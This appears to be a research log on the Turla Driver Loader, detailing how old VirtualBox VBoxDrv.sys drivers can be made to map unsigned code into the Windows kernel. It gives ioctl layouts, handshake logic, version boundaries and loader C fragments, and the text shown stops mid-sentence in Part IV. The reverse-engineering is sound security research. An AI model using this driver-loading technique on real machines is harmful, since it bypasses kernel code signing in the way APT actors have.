# Turla Driver Loader: The Epilogue

If you are looking for actual project readme - [Actual TDL README](TDL.md)

## Re-engineering the Turla Driver Loader across a few generations of VBoxDrv - a research log

*December 2026, N.Rin, EP_X0FF*

*Original materials: August-September 2019, N.Rin, EP_X0FF, MP_ART with credits to R136a1*

---

**Abstract.** TDL (Turla Driver Loader) abuses a *by-design* weakness of the VirtualBox support
driver (`VBoxDrv.sys`): on pre-3.2 builds, any administrator can have the driver allocate
executable memory, upload raw bits, and call them - no CVE, no corruption primitive, no patch.
VirtualBox 3.2 re-engineered the interface and closed it. We assembled a corpus of driver
generations from 1.6.2 to 5.0.40, read the Open Source Edition sources, mapped the ioctl
schema empirically with `supprobe`, and reconstructed the version-handshake algorithm that
lets one loader talk to five driver generations. A Windows 10 RS2 kernel change turned the
original trigger into a bugcheck; the fix was not a new shellcode but a different ioctl. The
fork now covers the whole pre-3.2 window automatically, with loader-side defects fixed along
the way.

**Scope and disclaimer.** This is defensive/research work, done on disposable VMs with
snapshots. Most of the research was done in 2019 for planned publication on kernelmode.info,
near the end of that forum; the materials then remained in an archive awaiting publication for
years. They have been refined and combined for this text, with new information added (several
publications since 2019 have covered Turla and the affected VBoxDrv driver). The drivers
involved are legitimately signed binaries with real histories in the wild (Turla 2014,
AcidBox 2017); the loader is a published, public research tool (hfiref0x/TDL) used here as the
analysis vehicle. Everything the loader maps is a local test driver. Nothing here is a 0day:
the LDR route died in VirtualBox 3.2 (2010-era code), the transport bug was patched in 1.6.4,
and the oldest driver generations (≤ 2.2.0) are refused by the modern Windows blocklist
anyway, but... Microsoft is Microsoft.

---

## Contents

- Part I - The hunt: finding the drivers
- Part II - Reading VirtualBox: the SUPDrv interface under the microscope
- Part III - The handshake algorithm
- Part IV - DISPATCH_LEVEL: the bug that bugchecked, and the ioctl that fixed it
- Part V - The loader pipeline, end to end
- Part VI - Where it ends: adjacent history
- Appendix A - TDL v2.0.0 execution log (serving as example)
- Appendix B - Sources

---

# Part I - The hunt: finding the drivers

## 1.1 The starting point

> **Plain-language takeaway.** We collected every vulnerable VBoxDrv generation we could find -
> the stock TDL 1.6.x image, drivers extracted from official VirtualBox installers, and the
> builds documented in Turla and AcidBox attacks - and embedded three of them in the loader.
> Public records said the technique works up to version 3.0.0; the rest of this log measures
> where it actually stops, and why.

The tree we work in is based on TDL 1.1.5 ("Furutaka"), public implementation of
the Turla VBoxDrv loader technique (alongside with never released 1.1.6 version). 
TDL 1.1.5 ships exactly one vulnerable driver: a 68,288-byte
PE32+ x64 image named as `vboxdrv_exploitable.sys`. Its PDB path
(`C:\vbox\branch\w64-1.6\...`) dates it to a 2008 build off the 1.6 branch of VirtualBox.
The binary is signed by InnoTek - Sun Microsystems acquired InnoTek only later, in February
2008, so this generation predates the deal. It imports no IRQL management at all (a fact that
becomes very important in Part IV), and it predates every hardening idea Oracle later applied
to the same interface.

That single binary defined the classic TDL capability envelope: the loader could only talk to
drivers that still spoke the 1.6-era ioctl dialect. The question that started this whole effort
was simple to state: *how far does that dialect actually reach, where exactly does it break, and
can one loader be taught to speak every pre-break generation automatically?*

## 1.2 Building a corpus

The answer needed drivers, and lots of them, in every generation. Three source families ended
up in `vbox_corpus/`:

- **Open Source Edition tarballs** - 1.6.6, 2.1.4, 3.2.10, 3.2.12 - giving us exact
  `SUPDrv.c` / `SUPDrvIOC.h` sources for the schema analysis in Parts II and III.
- **Official Windows installers** (release tarballs for the 4.x/5.0 line), from which clean,
  vendor-signed `VBoxDrv.sys` images were extracted (Sun in the 3.x era, Oracle later).
- **APT controls** - driver images with a public in-the-wild history: the 2.2.0 build
  (`VBoxDrv.sys v2.2.0 r45846`, IOC `0x000a0009`) that Unit42 later documented as the AcidBox
  actor's driver of choice in 2017 attacks, and the 1.6.2 image Turla itself repurposed, whose
  fresh attacks ThreatPost covered in 2020.

Two independent public records pinned the expected boundary before we probed anything. Unit42's
AcidBox write-up states the Turla-style exploit "is often incorrectly referred to as
CVE-2008-3431" and "abuses two vulnerabilities, only one of which was fixed in
CVE-2008-3431" - the other one, **found by Turla, was never patched in the affected era**. The
same write-up adds: "the exact same exploit, with only a small modification ... can be used on
all VBoxDrv.sys versions up to 3.0.0". ThreatPost's coverage of the 2020 wave says the same in
fewer words: fresh attacks against `VBoxDrv.sys v1.6.2, along with all other versions up to
v3.0.0`. So the wild record puts the exploitable range at **≤ 3.0.0 inclusive** - precisely
between our corpus's 2.2.0 (predicted alive) and 3.2.12 (predicted dead). The probe work in
Part II was designed to test exactly that line from the schema side.

## 1.3 Two routes through the same wall

One clarification the corpus forced us to make early: "the VirtualBox driver exploit" is two
different things that happen to die inside the same 3.0 → 3.2 window.

1. **The corruption route (Turla original; AcidBox repurposed).** Per Unit42, a crafted
   `DeviceIoControl` overwrites a kernel address - "overwriting the function pointer of
   `supdrvIOCtlFast` to redirect execution to shellcode" - and Turla used it to deactivate
   DSE, then loaded unsigned payload drivers normally. Our probe deliberately does not exercise
   this route; it only documents it.
2. **The by-design LDR route (TDL; our axis).** Cookie handshake, `LDR_OPEN`, `LDR_LOAD` raw
   upload into driver-allocated executable memory, then a trigger. No corruption involved.
   This is the route TDL implements and the only one this log follows.

Both routes fall inside the same version window, which is why a single boundary fits both the
wild record and (as we show later) the probe results.

## 1.4 Three generations embedded, one loader default

Once the loader could speak multiple generations (Parts II–III), the natural step was to embed
the researched images so a run needs no external files. Since 2.0.0 the loader carries three
RCDATA resources:

| Resource | File (`Source/Furutaka/drv/`) | Generation | Size | IOC |
|---|---|---|---|---|
| 1 (default) | `vboxdrv_316.sys` | 3.1.6 x64, Sun-signed, extracted from the official `VirtualBox-3.1.6-59338-Win.exe` installer | 193,808 B (`0x2f510`) | `0x00100001` |
| 2 | `vboxdrv_162.sys` | original 1.6.x image shipped with TDL 1.1.5, byte-identical to `vbox_corpus/controls/vboxdrv_1_6_2.sys` | 68,288 B (`0x10ac0`) | `0x00070002` |
| 3 | `vboxdrv_220.sys` | 2.1.4/2.2.0-era corpus APT control | 152,208 B (`0x25290`) | `0x000a0009` |

The command line grew a selector:

```
loader DriverToLoad [-316 | -162 | -22x | vboxdrv.sys] [iocversion-hex]
```

`loader mydrv.sys` defaults to the embedded 3.1.6 image - the rig-confirmed route - while
`-162` and `-22x` select the older generations, and an external image path (with optional
forced IOC) remains available. The `-162` case carries a special handshake seed discussed in
Part III.

# Part II - Reading VirtualBox: the SUPDrv interface under the microscope

## 2.1 What the interface offers (and why it existed)

> **Plain-language takeaway.** VirtualBox's driver ships a legitimate kernel-module loader, and
> up to version 3.1.x it will map and run raw bits for any administrator who asks - no bug
> required, by design. Reading the sources gave us two tools: a reliable rule for reading error
> codes (87 = wrong request shape), and the exact place the design changed - 3.2.0 rewired the
> loader onto the NT loader and shut the door.

`VBoxDrv.sys` is the kernel side of VirtualBox's support library (SUPDrv). Its user-mode
clients open `\\.\VBoxDrv`, establish a session through a cookie ioctl, and then use the same
session to ask the driver to *load ring-0 modules* - the VMM runs as an R0 module loaded through
this very interface. That loader is what TDL abuses, and it is worth stating plainly why it is
an administrator-to-kernel primitive rather than a bug:

- `SUP_IOCTL_LDR_OPEN` asks the driver to create an image slot. In the 1.6/2.x era the driver
  allocates the image memory itself (`RTMemExecAlloc`) and returns the base - the caller never
  supplies memory.
- `SUP_IOCTL_LDR_LOAD` uploads the raw image bits into that slot and registers entry points.
- A *trigger* ioctl makes the driver call a registered entry point with caller-controlled
  arguments.

No signature checks, no privilege model beyond "you opened the device, which requires admin",
no DSE interaction. The 1.6.x design simply predates the threat model that makes any
admin-to-R0-bit-execution interface unacceptable. It was never CVE'd and never patched; it was
*replaced*.

## 2.2 The dispatcher's guards, and the error-87 signature

Reading the OSE sources turned two dispatcher behaviors into load-bearing facts for everything
that follows. In `supdrvIOCtl`, before any request handler runs:

- **`REQ_CHECK_SIZES`**: `Hdr.cbIn` / `Hdr.cbOut` must equal the request's `SIZE_IN`/`SIZE_OUT`
  *exactly* - including union tail padding (see 2.4 for the arithmetic).
- **`REQ_CHECK_EXPR`**: per-request invariants (`cbImageBits > 0`, `cbImageBits <
  cbImageWithTabs`, non-empty `szName`, and so on).

A failed check returns from `supdrvIOCtl` *directly* with a failed supdrv status, which the
Windows driver maps to `STATUS_INVALID_PARAMETER` → Win32 error 87 at the `DeviceIoControl`
layer - **the request header `rc` is never touched**. Only well-formed requests produce a
visible header `rc`. This gave us a sharp diagnostic instrument: *error 87 = you sent the wrong
shape; header rc ≠ 0 = you reached the handler and it refused you*. Nearly every misstep in
Parts II and III was classified in one observation with this rule.

## 2.3 supprobe: measuring the schema instead of guessing it

To avoid experimenting with the real loader, we built `supprobe.c` - a single-file Win32 tool
derived from TDL's own `SUP_IOCTL_COOKIE` + `SUP_IOCTL_LDR_OPEN` handshake logic. It maps no
code and executes nothing: it installs the target `vboxdrv.sys` as a service, opens the device,
negotiates the cookie with per-version constants, attempts to open a loader session, prints
everything it learns, and stops and removes its service on exit. Every "what does this
generation accept" question became a five-second probe run with a printed verdict.

The probe classifies its outcome by exit code (0 schema accepted / 1 cookie ok, LDR_OPEN
refused / 2 cookie failed / 3 device open refused / 4 driver load refused / 5 aborted /
6 usage), and its predictions were written down *before* each run. A selection of the recorded
matrix:

| Run | Sample | Constants | Observed |
|---|---|---|---|
| 1 | `vboxdrv_1_6_2.sys` | `0x0` / `0x00070002` | exit 0 - schema accepted; session cookie `0x62697264`, session version `0x00070002`, cFunctions = 83, LDR_OPEN rc = 0, needs loading = 1 |
| 2 | `VBoxDrv-3.2.12-x64.sys` (probe v1) | `0x000a0009` / `0x000a0000` | exit 2 - cookie rejected, rc = −11 (`VERR_VERSION_MISMATCH`), driver version `0x00140001` (the driver's true IOC) leaked in the failure response |
| 3 | 3.2.12 (probe v2, auto-retry `0x00140001`) | - | exit 1 - cookie ok, cFunctions = 185; all three LDR_OPEN profiles bounced with error 87 (exact-size rule; fn 5 is `LDR_FREE` in 3.2.x) |
| 4 | 3.2.12 (probe v3, B196/f3, cbIn 264) | - | exit 1 - B196 reached the loader handler, header rc = −618 (`VERR_LDR_GENERAL_FAILURE`) - native R0 loader refusing an empty `szFilename` |
| 5 | `VBoxDrv-4.0.24-x64.sys` (probe v4) | auto → `0x00180000` | exit 1 - cookie ok, cFunctions = 212; B260/f3 accepted, refused with −618 exactly as predicted |
| 6 | `VBoxDrv-4.3.12-x64.sys` (probe v4) | auto → `0x001a0007` | exit 1 - cookie ok, cFunctions = 256; same B260 pattern |

Two output artifacts from run 4 were worth pinning down because they look like driver output
but are neither: `base=0x0000100000001100` on a refused open is the METHOD_BUFFERED *echo* of
the request (the `Out.pvImageBase` union member overlays the `In` dword pair - cbImageBits
`0x1000` high, cbImageWithTabs `0x1100` low), and `needs_loading=102` is `0x66` = ASCII `f` -
the first byte of the probe's `szName` "furutaka". On a refused open the driver never writes
the Out union, so the kernel copies the request bytes back. Knowing that saved us from
inventing a phantom "image base" behavior.

The `cFunctions` readback turned into a per-version fingerprint across four generations:
1.6.2 = 83, 3.2.12 = 185, 4.0.24 = 212, 4.3.12 = 256 - it is the size of the driver's SUPR0
function table `g_aFunctions`, not a loader image count. Session cookie `0x62697264` reads as
ASCII `drib` (`BIRD_INV`, "bird" reversed) and is driver-generated in every generation we
probed - not a probe constant.

## 2.4 The 3.2.12 source verification: every dynamic artifact gets a source line

The decisive moment here is a source verification on 3.2.12 against its OSE sources (`SUPDrvIOC.h`,
`SUPDrv.c`). The struct arithmetic on x64 (the union inherits the 8-byte alignment of
`Out.RTR0PTR` and is tail-padded) anchors every size we measured:

- `SUPREQHDR` = 24 bytes. `SUPCOOKIE.u.In` = `szMagic[16]` + ReqVersion + MinVersion = 24;
  `u.Out` = 5 × u32 + `pSession` (R0 pointer) = 32 → `sizeof(SUPCOOKIE)` = 56, SIZE_IN 48,
  SIZE_OUT 56.
- `SUPLDROPEN.u.In` (3.2.12) = `cbImageWithTabs` + `cbImageBits` + `szName[32]` +
  `szFilename[196]` = 236 → union padded to 240 → **cbIn = 264**. 4.0+ (`szFilename[260]`):
  In 300 → union 304 → **cbIn 328**. 1.6.x A-form (`{cbImage, szName[32]}`): In 36 → union
  40 → **cbIn 64**.
- Request numbering in 3.2.x: `LDR_OPEN` = function 3, `LDR_FREE` = function 5,
  `LDR_LOAD` = BIG function 4 - closing run 2's diagnosis that the 1.6-era function 5 hits
  `LDR_FREE` on 3.2.x. `LDR_LOAD`'s SIZE_IN works out to **108 + cbImage** on x64.

Measured → anchor table (excerpt):

| Measured artifact | 3.2.12 source anchor |
|---|---|
| driver/session version `0x00140001` | `#define SUPDRV_IOC_VERSION 0x00140001` |
| cookie handshake values | `SUPCOOKIE_MAGIC "The Magic Word!"`, `SUPCOOKIE_INITIAL_COOKIE 0x69726f74` ('tori') |
| cFunctions readback (185) | `u.Out.cFunctions` - "Number of functions available for the SUP_IOCTL_QUERY_FUNCS request" |
| B196 accepted at cbIn 264 | `SUP_IOCTL_LDR_OPEN_SIZE_IN` = `sizeof(SUPLDROPEN)` = 264 |
| B260/A error 87 | `REQ_CHECK_SIZES` + `REQ_CHECK_EXPR` run **before** `supdrvIOCtl_LdrOpen`; a failed check returns from `supdrvIOCtl` directly → error 87, header rc untouched |
| rc = −618 specifically | `supdrvOSLdrOpen` NTSTATUS switch maps listed statuses; everything else falls to `default: rc = VERR_LDR_GENERAL_FAILURE`. An empty `szFilename` becomes `\??\` + "" and `ZwSetSystemInformation` fails outside the listed cases |

The source also pinned four quirks of this build, which is exactly the kind of texture that
never survives into documentation:

- `REQ_CHECK_EXPR(..., cbImageBits > 0)` appears **twice** - copy-paste artifact.
- The code requires `cbImageBits < cbImageWithTabs` *strictly*, while the header comment says
  "(Less or equal to cbImageWithTabs.)" - stricter than documented.
- The shared-name re-open path (`cUsage++`, returns the existing image) carries a verbatim
  `@todo check cbImageBits and cbImageWithTabs here` - the size re-check is genuinely absent.
- `supdrvCheckInvalidChar` rejects an 18-character punctuation blacklist in `szName` - a
  B-generation check the A generation never had; the probe's "furutaka" passes it, which is why
  B196 lands at the handler layer (rc −618) rather than at error 87.

## 2.5 The structural finding: why the TDL surface dies at 3.2.x

The structural conclusion:

1. `supdrvIOCtl_LdrOpen` sets `pImage->fNative = true` unconditionally and calls
   `supdrvOSLdrOpen`, which converts `szFilename` to a `\??\` UTF-16 path and loads a real
   on-disk PE through `ZwSetSystemInformation` (`SystemLoadGdiDriverInSystemSpace`).
   The image goes through the NT loader, i.e. kernel-mode code signing: the switch maps `0xC0000428`
   (`STATUS_INVALID_IMAGE_HASH`) → `VERR_LDR_IMAGE_HASH`, so unsigned bits are refused at this
   layer.
2. The only path to the 1.6.x-style custom loader (`RTMemExecAlloc` + raw-bit upload - the
   primitive TDL exploited) is `rc == VERR_NOT_SUPPORTED` from `supdrvOSLdrOpen`. On AMD64 both
   doors are shut: the `VBOX_WITHOUT_NATIVE_R0_LOADER` branch `#error`s on non-x86, and AMD64's
   `STATUS_INVALID_INFO_CLASS` maps to `VERR_NOT_IMPLEMENTED` ("Unwind will crash and BSOD, so
   no fallback here!"). The fallback is structurally unreachable on Win x64.
3. Even a successful native load is cross-checked: `cbImageBits == Info.ImageLength`, else
   unload + `VERR_LDR_MISMATCH_NATIVE`.

That is the research thesis in code: the 1.6.x unsigned-mapping interface did not die of a
security fix - **3.2.x re-engineered the load path onto the native NT loader and removed the
x64 fallback**, which is exactly where every probe session now terminates (rc −618 at the
handler, cookie and request plumbing fully alive).

## 2.6 The 3.0.x/3.1.x renumbering, learned the hard way

Before the probe existed, the loader itself hit the next wall. The first adaptive-handshake
Furutaka build against clean `VBoxDrv_3.1.6_x64.sys` (build 19044) negotiated perfectly - the
driver reported `IOC 0x00100001`, the retry worked, handshake OK (`cFunctions 133`) - and then
`SUP_IOCTL_LDR_OPEN` failed with Win32 error 87. Cause, per the corpus dispatcher sources
(`corpus_src/3.0.8`, `corpus_src/3.1.6/SUPDrv.c`): **the 3.0.0 renumbering moved the loader
requests while everything else stayed**:

| Request | 1.6/2.x code | 3.0.x/3.1.x code | 3.1.6 sizes (cbIn/cbOut) |
|---|---|---|---|
| `SUP_IOCTL_LDR_OPEN` | fn 5 (`0x228214`) | fn 3 (`0x22820C`) | 64 / 40 |
| `SUP_IOCTL_LDR_LOAD` | BIG 6 (`0x228218`) | BIG 4 (`0x228210`) | `offsetof(achImage)+cbImage` / 24 |
| `SUP_IOCTL_LDR_FREE` | fn 7 (`0x22821C`) | fn 5 (`0x228214`) | 32 / 24 |
| `SUP_IOCTL_SET_VM_FOR_FAST` | fn 19 (`0x22824C`) | fn 19 - unchanged | 32 / 24 |
| `SUP_IOCTL_FAST_DO_NOP` | FAST 66 (`0x22830B`) | FAST 66 - unchanged | fast path |

Function 5 sent to a 3.1.6 driver lands in the `LDR_FREE` case and dies in `REQ_CHECK_SIZES`
(sent 64/40 vs required 32/24) → error 87 with no header rc - the same refusal signature the
probe later documented on 3.2.12. The x64 request layouts are byte-identical between
1.6/2.x and 3.0/3.1, so only the function codes move; `SUPLDRLOAD` already carries
`pfnModuleInit`/`pfnModuleTerm` in 2.1.4 (corpus-verified), so the TDL struct needed no change
either.

The fix in 2.0.0 is a runtime generation ladder in `TDLExploit`, driven by the negotiated
session version (which, on success, *is* the driver's `SUPDRV_IOC_VERSION`):

```c
if (Cookie.u.Out.u32SessionVersion >= SUPDRV_IOC_VERSION_3_2) {
    /* 3.2.0+ replaced the A-form LDR_OPEN with the B-form + native file
       loader - this in-memory loader does not implement it */
    cuiPrintText(TEXT("Ldr: driver is 3.2+ (IOC 0x...), "
        "B-form LDR_OPEN not supported by this loader"), TRUE);
    break;
}
if (Cookie.u.Out.u32SessionVersion >= SUPDRV_IOC_VERSION_3_0) {
    g_uCtlLdrOpen    = SUP_IOCTL_LDR_OPEN_30;    /* fn 3  */
    g_uCtlLdrLoad    = SUP_IOCTL_LDR_LOAD_30;    /* BIG 4 */
    g_uCtlLdrFree    = SUP_IOCTL_LDR_FREE_30;    /* fn 5  */
    g_uCtlCallVMMR0  = SUP_IOCTL_CALL_VMMR0_30;  /* fn 7  */
    cuiPrintText(TEXT("Ldr: 3.0.x/3.1.x wire forms selected "
        "(LDR_OPEN f3, LDR_LOAD BIG4, LDR_FREE f5, CALL_VMMR0 f7)"), TRUE);
}
else {
    cuiPrintText(TEXT("Ldr: 1.6.x/2.x wire forms in use "
        "(LDR_OPEN f5, LDR_LOAD BIG6, LDR_FREE f7, CALL_VMMR0 f9)"), TRUE);
}
```

## 2.7 The 3.1.6 execution path, source-verified

With the wire forms fixed, the 3.1.6 kernel-side path was verified against the dispatcher
sources so the loader only sends requests the driver will accept:

- `supdrvIOCtlFast` (3.1.6 `SUPDrv.c:995-1031`): `FAST_DO_NOP` calls
  `pDevExt->pfnVMMR0EntryFast(pSession->pVM, idCpu, SUP_VMMR0_DO_NOP)` - gated only on
  `pSession->pVM` (set by `SET_VM_FOR_FAST`; the loader's `0x1a000` handle passes the
  VALID_PTR + page-alignment gate, `SUPDrv.c:1476-1489`) and `pDevExt->pfnVMMR0EntryFast`
  (set by `LDR_LOAD`'s `supdrvLdrSetVMMR0EPs`).
- `supdrvIOCtl_LdrLoad` (3.1.6 `SUPDrv.c:3509-3677`): `pvVMMR0` is only NULL-checked (the
  range check is an explicit `@todo`), while `EntryInt`/`Fast`/`Ex` must lie inside
  `[pvImageBase, pvImageBase+cbImage)` - the loader passes `ImageBase` for all three, so both
  rules are satisfied. `pfnModuleInit` is called if non-NULL and in-image (we keep it NULL;
  the bootstrap runs via the trigger, as on 2.x). Zero symbol/string tables pass. Image size
  must match the `LDR_OPEN` value.
- The 3.1.6 Windows slow path has no input-size cap (`SUPDrv-win.cpp:355-407`): it only
  requires `InputBufferLength == Hdr.cbIn` and `OutputBufferLength == Hdr.cbOut`, so the
  payload-sized `LDR_LOAD` passes.

## 2.8 End line confirmed live

The full chain - adaptive handshake, `LDR_OPEN` f3, `LDR_LOAD` BIG4, trigger execution,
`LDR_FREE` - was confirmed by the authors against `VBoxDrv_3.1.6_x64.sys` (build 19044) with
a real payload driver. That closed the schema story end to end: the primitive survives
through 3.1.x and dies at 3.2.0, exactly where the sources said it would.

---

# Part III - The handshake algorithm

> **Plain-language takeaway.** The version handshake is one rule - "match the major interface
> version" - and it never changed across a decade of drivers. Even better: when the driver
> rejects a handshake, the failure response states its true version. The loader therefore
> hardcodes nothing; it asks, gets refused, and retries with the number the driver just
> disclosed.

## 3.1 Anatomy of the cookie request

Every SUPDrv session starts with `SUP_IOCTL_COOKIE`. The request is a `SUPCOOKIE` structure -
56 bytes on x64, sent with `cbIn = 48`, `cbOut = 56` - whose input union carries a 16-byte
magic string and two version fields; the output union carries the driver's answers:

```c
typedef struct _SUPCOOKIE {
    SUPREQHDR               Hdr;                 /* 24 bytes: cookie, session cookie,
                                                     cbIn, cbOut, fFlags, rc     */
    union {
        struct {
            char            szMagic[16];         /* "The Magic Word!"            */
            uint32_t        u32ReqVersion;       /* requested interface version  */
            uint32_t        u32MinVersion;       /* minimum acceptable version   */
        } In;
        struct {
            uint32_t        u32Cookie;           /* echoed initial cookie        */
            uint32_t        u32SessionCookie;    /* session cookie               */
            uint32_t        u32SessionVersion;   /* version for this session     */
            uint32_t        u32DriverVersion;    /* the driver's true IOC        */
            uint32_t        cFunctions;          /* SUPR0 table size (fingerprint) */
            PVOID           pSession;            /* R0 session handle            */
        } Out;
    } u;
} SUPCOOKIE, *PSUPCOOKIE;
```

The caller sets `Hdr.u32Cookie = SUPCOOKIE_INITIAL_COOKIE` - `0x69726f74`, ASCII `'tori'` -
and copies `SUPCOOKIE_MAGIC` (`"The Magic Word!"`) into `szMagic`. On success the driver mints
a session cookie (`0x62697264`, ASCII `drib`, symbolically `BIRD_INV`), sets
`u32SessionVersion`, and reports its own `SUPDRV_IOC_VERSION` in `u32DriverVersion`.

## 3.2 The negotiation rule

The 3.2.12 OSE sources state the acceptance rule in one sentence - "Match the version. The
current logic is very simple, match the major interface version." (`SUPDrv.c`) - which
translates to:

```
accept iff  MinVersion <= SUPDRV_IOC_VERSION
        and (MinVersion >> 16) == (SUPDRV_IOC_VERSION >> 16)   /* major must match */
    session version = SUPDRV_IOC_VERSION
```

Two properties of this rule drive everything the loader does. First, the **major** (high 16
bits) must match the driver's exactly - a `MinVersion` whose major is too old or too new is
rejected outright. Second, on rejection the handler still fills `u32DriverVersion` with the
driver's real `SUPDRV_IOC_VERSION` - the driver *tells you what it is* even when it refuses
you. The cookie handler in the generations we checked never reads `u32ReqVersion` at all:
acceptance depends on `u32MinVersion` alone.

## 3.3 The adaptive handshake

The loader therefore never hardcodes a version. The first attempt uses the configured minimum
(zero, unless a per-image seed applies - see 3.4); if the driver answers
`VERR_VERSION_MISMATCH`, the loader reads `u32DriverVersion` out of the failure response and
retries with `Req = Min = <reported IOC>`:

```c
Cookie.u.In.u32ReqVersion = g_u32ReqVersion;    /* 0 in adaptive mode        */
Cookie.u.In.u32MinVersion = g_u32MinVersion;    /* 0, or a per-image seed    */
RtlCopyMemory(Cookie.u.In.szMagic, SUPCOOKIE_MAGIC, sizeof(SUPCOOKIE_MAGIC));

if (!DeviceIoControl(g_hVBox, SUP_IOCTL_COOKIE,
    &Cookie, SUP_IOCTL_COOKIE_SIZE_IN, &Cookie,
    SUP_IOCTL_COOKIE_SIZE_OUT, &bytesIO, NULL))
{
    /* ioctl-layer failure, win32 error printed */
    break;
}

if (Cookie.Hdr.rc != VINF_SUCCESS) {
    /* the version gate fails quietly: supdrvIOCtl returns STATUS_SUCCESS
       even on rejection, the verdict lives in Hdr.rc + u32DriverVersion */
    if (Cookie.Hdr.rc == VERR_VERSION_MISMATCH &&
        g_fIOCForced == FALSE &&
        Cookie.u.Out.u32DriverVersion != 0 &&
        Cookie.u.Out.u32DriverVersion != 0xffffffff)
    {
        uIOCVersion = Cookie.u.Out.u32DriverVersion;
        cuiPrintText(TEXT("Ldr: driver reports IOC version 0x...,"
            " retrying handshake"), TRUE);

        RtlSecureZeroMemory(&Cookie, sizeof(SUPCOOKIE));
        Cookie.Hdr.u32Cookie      = SUPCOOKIE_INITIAL_COOKIE;
        Cookie.Hdr.cbIn           = SUP_IOCTL_COOKIE_SIZE_IN;
        Cookie.Hdr.cbOut          = SUP_IOCTL_COOKIE_SIZE_OUT;
        Cookie.Hdr.fFlags         = SUPREQHDR_FLAGS_DEFAULT;
        Cookie.u.In.u32ReqVersion  = uIOCVersion;
        Cookie.u.In.u32MinVersion  = uIOCVersion;
        RtlCopyMemory(Cookie.u.In.szMagic, SUPCOOKIE_MAGIC,
            sizeof(SUPCOOKIE_MAGIC));
        /* second attempt: accepted, because Min == driver IOC exactly */
        DeviceIoControl(g_hVBox, SUP_IOCTL_COOKIE, ...);
    }
    ...
}
```

This is probe v5 semantics ported into the loader, and it is why one binary negotiates with
every generation in the corpus: the *driver* supplies the version, the rule does the rest.
The sequence the authors see on 3.1.6 is exactly the probe's dance:

```
Ldr: driver reports IOC version 0x0000000000100001, retrying handshake
Ldr: cookie handshake OK, driver IOC 0x0000000000100001, session version 0x0000000000100001, cFunctions 133
```

An explicit IOC version on the command line (`loader mydrv.sys <image> 0xa0009`) forces
`Req = Min` exactly and disarms the retry (`g_fIOCForced`), for controlled experiments.

## 3.4 The -162 seed: one generation outside the rule's verified range

One image needed special handling. The embedded original 1.6.x binary predates the 1.6.6
through 5.0.40 range in which the Min=0 probe was source-verified, so its behavior under a
Min=0 probe is unproven. Rather than gamble, the loader seeds the handshake with the *exact
pair TDL 1.1.5 sent to this very binary* - `Req = 0, Min = 0x00070002` (pristine
`main.c`) - and keeps the adaptive retry armed behind the seed as a fallback:

```c
if (uEmbeddedImage == TDL_IMG_162 && g_fIOCForced == FALSE && g_u32MinVersion == 0) {
    g_u32ReqVersion = 0;
    g_u32MinVersion = SUPDRV_IOC_VERSION_1_6;   /* 0x00070002 */
    cuiPrintText(TEXT("Ldr: -162 selected, cookie handshake seeded with Min=0x70002"), TRUE);
}
```

Probe run 1 had already confirmed the 1.6.2 control accepts this pair unchanged (exit 0,
schema accepted), so the seed is not an assumption - it is the recorded working pair.

## 3.5 What the handshake told us about the boundary

With negotiation solved, the remaining era-dependence collapsed into one place: the loader
request *forms* (the 3.0 renumbering and the 3.2 B-form, both established in Part II). The
probe pinned the B-form's own era boundary empirically *from both sides*: 3.2.12 accepts
cbIn 264 and rejects 328, while both 4.x drivers accept 328 and reject 264 - so the
`szFilename[196] → [260]` schema boundary sits exactly between 3.2.x and 4.0.x.

Putting the pieces together produced the final generation table the loader (and this article)
is built around:

| Driver | IOC (`SUPDRV_IOC_VERSION`) | LDR_OPEN | Loader layout | exact cbIn |
|---|---|---|---|---|
| 1.6.2 (Turla wild) | `0x00070002` | fn 5 | A: `{cbImage, szName[32]}` | 64 |
| 2.2.0 r45846 (AcidBox wild) | `0x000a0009` | fn 5 | A | 64 |
| 3.1.6 (loader default) | `0x00100001` | fn 3 | A | 64 |
| 3.2.12 | `0x00140001` | fn 3 | B196: `{WithTabs, Bits, szName, szFilename[196]}` | 264 |
| 4.0.24 | `0x00180000` | fn 3 | B260: `{..., szFilename[260]}` | 328 |
| 4.1.44 (hardened) | `0x00190001` | fn 3 | B260 | 328 |
| 4.2.36 (hardened) | `0x001a0009` | fn 3 | B260 | 328 |
| 4.3.12 | `0x001a0007` | fn 3 | B260 | 328 |
| 5.0.40 (hardened) | `0x00240000` | fn 3 | B260 | 328 |

The handshake rule itself never changed from 1.6.6 through 5.0.40 - "match the major
interface version" held across a decade. What changed underneath it is what the wire-form
ladder (3.0) and the capability boundary (3.2) are made of.

---

# Part IV - DISPATCH_LEVEL: the bug that bugchecked, and the ioctl that fixed it

> **Plain-language takeaway.** The Windows 10 Creators Update made the old trigger ioctl deliver
> shellcode at DISPATCH_LEVEL, where `PsCreateSystemThread` bugchecks. The fix was not new
> shellcode: the same driver offers a slower, buffered ioctl that reaches the very same entry
> point at PASSIVE_LEVEL on every Windows version. Switching request numbers fixed the crash.

## 4.1 The incident

On 2017-04-17 - right after the Windows 10 Creators Update rollout - TDL issue #15 was filed:
"BSOD on Windows 10 [15063]", bugcheck `IRQL_UNEXPECTED_VALUE` inside `PsCreateSystemThread`
at the exploit stage. hfiref0x's reply on 2017-04-20 is the definitive record, and it contains
the entire problem statement:

> The reason of this bugcheck is changes affecting VirtualBox driver code execution. Prior to
> Windows 10 RS2 code executing on exploit stage runs at IRQL = PASSIVE_LEVEL. Starting from
> Windows 10 RS2 (15063) the IRQL on this stage is DISPATCH_LEVEL which is the reason of
> bugcheck because PsCreateSystemThread needs PASSIVE_LEVEL. [...] your code at fake
> DriverEntry will also run on DISPATCH_LEVEL on RS2+ which limits some kernel mode API usage.
> And it is fatal error to lower Irql if you are not one who rised it.

TDL 1.1.1 (uploaded the same day) reworked the bootstrap to call the payload `DriverEntry`
directly instead of creating a system thread - a workaround that trades the crash for a
constraint: the payload now inherits the ambient IRQL and can no longer use PASSIVE-only APIs.
We wanted the diagnosis.

## 4.2 Who sets the IRQL: reading the trigger path

The trigger is synchronous on the issuing thread; no VBox generation in our corpus switches threads
or work items on the fast path:

```
DeviceIoControl(SUP_IOCTL_FAST_DO_NOP)     user thread enters at PASSIVE_LEVEL
  -> IopXxxControlFile -> IofCallDriver    IRQL = whatever the kernel delivers
  -> VBoxDrvNtDeviceControl (IRP_MJ_DEVICE_CONTROL)
       FAST codes -> supdrvIOCtlFast(...)  [glue may raise IRQL here]
         -> pDevExt->pfnVMMR0EntryFast()   = shellcode entry, inherits IRQL
```

`supdrvIOCtlFast` itself never manages IRQL in any generation cached here (1.6.6 through
3.1.6: bare call, no lock, no raise). So shellcode IRQL = kernel-delivered IRQL plus whatever
